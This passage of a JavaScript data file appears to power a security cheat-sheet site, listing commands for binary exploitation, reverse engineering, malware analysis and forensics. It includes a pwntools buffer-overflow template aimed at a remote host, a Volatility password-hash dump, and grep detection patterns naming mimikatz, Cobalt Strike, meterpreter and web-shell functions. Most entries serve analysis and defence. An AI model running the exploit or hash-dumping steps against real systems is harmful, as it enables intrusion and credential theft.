      {c:"# Pwntools exploit template",k:"from pwn import *\ncontext.arch = 'amd64'\ncontext.log_level = 'debug'\n\n# p = process('./binary')\np = remote('target.com', 1337)\n\n# EIP/RIP control\noffset = cyclic_find(0x61616161)\npayload = b'A' * offset\npayload += p64(0xdeadbeef)  # return address\n\np.sendline(payload)\np.interactive()"},
      {c:"# GDB pwndbg commands",k:"gdb -q ./binary\npwndbg> start\npwndbg> next\npwndbg> checksec\npwndbg> vmmap\npwndbg> heap\npwndbg> rop"},
    ]},
    {title:"Reverse Engineering",color:"orange",tools:["Ghidra","radare2","Binary Ninja","strings","ltrace","strace"],commands:[
      {c:"# Initial file analysis",k:"file target_binary\nstrings -n 8 target_binary | grep -iE 'password|flag|key|secret|admin'\nexiftool target_binary"},
      {c:"# Ghidra analysis",k:"# Launch: ./ghidraRun\n# New project -> Import binary\n# Auto-analyze karo\n# Window -> Decompiler se C code dekho"},
      {c:"# Radare2 quick analysis",k:"r2 -A ./binary\n# Commands:\naaa    # analyze all\npdf @main  # disassemble main\nafl    # list functions\nviz    # visual mode\nq      # quit"},
      {c:"# Dynamic tracing",k:"ltrace -i ./binary 2>&1 | head -50  # library calls\nstrace -f ./binary 2>&1 | head -50  # system calls"},
      {c:"# CTF flag hunting",k:"strings binary | grep -i 'flag\\|ctf\\|HTB\\|TryHackMe'\nxxd binary | grep -i 'flag'\nbinwalk -e binary  # extract embedded files"},
    ]},
  ]},

  malware:{sections:[
    {title:"Static Analysis",color:"orange",tools:["strings","YARA","pestudio","Detect-It-Easy","VirusTotal","exiftool"],commands:[
      {c:"# Basic file analysis",k:"file malware.exe\nexiftool malware.exe\npefile malware.exe 2>/dev/null"},
      {c:"# String extraction",k:"strings malware.exe | grep -iE 'http|https|cmd|exec|powershell|base64|password|token'\nfloss malware.exe  # decoded obfuscated strings"},
      {c:"# Hash + VirusTotal check",k:"md5sum malware.exe\nsha256sum malware.exe\n# VT check:\ncurl -s 'https://www.virustotal.com/vtapi/v2/file/report?apikey=KEY&resource=SHA256'"},
      {c:"# YARA rule scan",k:"yara -r rules/ malware.exe\nyara -r /opt/yara-rules/ suspicious_file\n# Custom rule example:\n# rule suspicious { strings: $a = \"cmd.exe\" condition: $a }"},
      {c:"# PE imports analysis (malicious indicators)",k:"# Check for:\n# - CreateRemoteThread (process injection)\n# - VirtualAlloc + WriteProcessMemory (shellcode)\n# - RegSetValue (persistence)\n# - WSAStartup + connect (network)"},
    ]},
    {title:"Dynamic Analysis",color:"red",tools:["Cuckoo Sandbox","ANY.RUN","Wireshark","Process Monitor","x64dbg"],commands:[
      {c:"# Cuckoo sandbox submit",k:"cuckoo submit malware.exe\ncuckoo submit --package exe malware.exe\n# Web UI: http://localhost:8000"},
      {c:"# Network behavior monitoring",k:"sudo tcpdump -i eth0 -w malware_traffic.pcap\n# Phir Wireshark mein analyze karo\n# Inetsim ya FakeNet-NG se fake internet banao"},
      {c:"# ANY.RUN online sandbox",k:"# https://any.run - free tier available\n# Upload karein, live analysis dekhein\n# IOCs, network, process tree sab milega"},
      {c:"# Process Monitor (Windows)",k:"# sysinternals.com se download karo\n# Filter: Process Name contains 'malware'\n# Watch: Registry, File System, Network operations"},
      {c:"# Detect C2 communication",k:"# Wireshark filter:\nip.dst == SUSPICIOUS_IP\ndns.qry.name contains 'suspicious'\nhttp.request contains 'beacon'"},
    ]},
  ]},

  forensics:{sections:[
    {title:"Disk & Memory Forensics",color:"teal",tools:["Autopsy","Volatility3","dd","FTK Imager","sleuthkit","photorec"],commands:[
      {c:"# Disk image create",k:"sudo dd if=/dev/sda of=/mnt/evidence/disk.img bs=4096 conv=noerror,sync status=progress\nsha256sum disk.img > disk.img.sha256"},
      {c:"# Volatility3 memory analysis",k:"python3 vol.py -f memory.raw windows.info\npython3 vol.py -f memory.raw windows.pslist  # running processes\npython3 vol.py -f memory.raw windows.netscan  # network connections\npython3 vol.py -f memory.raw windows.cmdline  # command history\npython3 vol.py -f memory.raw windows.hashdump  # password hashes"},
      {c:"# File recovery",k:"photorec disk.img  # GUI file recovery\nforemost -i disk.img -o /tmp/recovered/ -t all  # CLI"},
      {c:"# Sleuthkit analysis",k:"mmls disk.img  # partition table\nfls -r disk.img > file_listing.txt  # file listing\nicat disk.img INODE_NUM > recovered_file  # extract by inode"},
    ]},
    {title:"Log Analysis & IR",color:"blue",tools:["Chainsaw","Hayabusa","ELK","grep","last","journalctl"],commands:[
      {c:"# Chainsaw Windows event logs",k:"./chainsaw hunt /path/to/evtx/ -s sigma_rules/ --mapping mappings/sigma-event-logs-all.yml -o results.csv"},
      {c:"# Hayabusa threat hunting",k:"./hayabusa csv-timeline -l -d /path/to/evtx/ -o timeline.csv\n./hayabusa logon-summary -l -d /path/to/evtx/"},
      {c:"# Linux auth log analysis",k:"cat /var/log/auth.log | grep 'Failed\\|Invalid\\|Accepted\\|session opened'\nlast -F -n 50  # login history\nlastb -F -n 50  # failed logins\ncat /var/log/syslog | grep -i 'error\\|warn\\|crit'"},
      {c:"# IOC hunting in logs",k:"grep -riE 'mimikatz|cobalt|meterpreter|empire|powershell.exe.*-enc|cmd.exe.*bypass' /var/log/ 2>/dev/null\ngrep -ri 'base64_decode\\|eval(\\|system(' /var/www/ 2>/dev/null"},
      {c:"# Windows PowerShell forensics",k:"Get-WinEvent -LogName Security | Where-Object {$_.Id -in @(4624,4625,4648,4720)} | Select TimeCreated,Id,Message\nGet-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' | Select TimeCreated,Message"},
    ]},
  ]},
};
